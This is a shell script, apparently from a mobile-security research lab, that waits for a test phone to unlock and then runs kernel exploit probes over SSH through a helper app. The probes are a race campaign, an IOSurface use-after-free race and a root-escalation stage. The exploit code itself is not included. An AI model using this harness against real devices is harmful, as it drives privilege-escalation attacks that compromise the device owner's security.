#!/bin/sh
# Wait for the MiPhone to be unlocked, then launch the helper and run the
# on-device oracle battery (CVE-2026-112507 request-table campaign;
# CVE-2026-112477 IOSurface UAF).
#
# The lock blocks the helper's SSH server: TCP connects but the KEX is reset
# (`kex_exchange_identification: read: Connection reset by peer`).  devicectl's
# error text is *not* a reliable lock signal -- a locked attempt can report the
# 4016 usage-assertion error instead of `Locked` (seen 2026-11-11), and a
# successful launch prints that same 4016 warning.  So the watcher keys on the
# only real signal: the helper answering `id` over SSH.  Every outer round it
# (re)launches the app, then probes SSH for ~45s; on the first successful answer
# it runs the battery and exits.
#
# A previous version launched once, slept a fixed 8s, and fired the battery --
# it lost the 02:03:54 unlock window to a not-yet-listening SSH server.  This
# version does not depend on launch success strings or on a fixed delay.
#
# Usage: lab/watch_unlock_oracle.sh [max_minutes]   (default 120)
set -u
UDID="${SPBY_UDID:-<DEVICE_UDID_14_6>}"
APP="${SPBY_APP:-com.sptm-lab.SPBYHelper2}"
MIN="${1:-120}"
OUT_DIR="results/krw_probe_2026-11-10e"
LOG="$OUT_DIR/unlock_oracle.log"
mkdir -p "$OUT_DIR"

log() { echo "$(date '+%Y-%m-%d %H:%M:%S') $*" >> "$LOG"; }
run_cmd() { python3 lab/spby_remote.py --host 127.0.0.1 run "$1" 2>&1; }
probe_ok() {
  [ -n "$1" ] && ! printf '%s' "$1" | grep -qiE \
      "reset by peer|kex_exchange|Connection refused|no route"
}

deadline=$(( $(date +%s) + MIN * 60 ))
log "watcher start (max ${MIN}m; SSH-readiness poll)"

round=1
ready=0
while [ "$(date +%s)" -lt "$deadline" ]; do
  xcrun devicectl device process launch --device "$UDID" --terminate-existing \
      "$APP" -- -startHelper >/dev/null 2>&1
  j=0
  while [ "$j" -lt 15 ]; do
    o="$(run_cmd id)"
    if probe_ok "$o"; then ready=1; break 2; fi
    j=$(( j + 1 ))
    sleep 3
  done
  if [ $(( round % 3 )) -eq 1 ]; then
    log "round $round: not ready ($(printf '%s' "$o" | head -1))"
  fi
  round=$(( round + 1 ))
  sleep 10
done

if [ "$ready" -ne 1 ]; then
  log "watcher exit: helper never answered after ${MIN}m"
  exit 2
fi
log "helper SSH ready: $(printf '%s' "$o" | head -1)"

{
  echo "==== oracle run $(date '+%Y-%m-%d %H:%M:%S') ===="
  echo "--- id ---"
  run_cmd "id"
  echo "--- uname ---"
  run_cmd "uname"
  echo "--- portcount ---"
  run_cmd "portcount"
  echo "--- ipc1race 20 4 (CVE-2026-112507 request-table campaign) ---"
  run_cmd "ipc1race 20 4"
  echo "--- iosclirace secs=12 churn=2 storm=4 sel17=24 (CVE-2026-112477 IOSurface UAF) ---"
  run_cmd "iosclirace secs=12 churn=2 storm=4 sel17=24"
  echo "--- uid0 (stage-C/D, expected errNoKernelPrimitive) ---"
  run_cmd "uid0"
} >> "$LOG" 2>&1
log "oracle complete; see $LOG"
exit 0
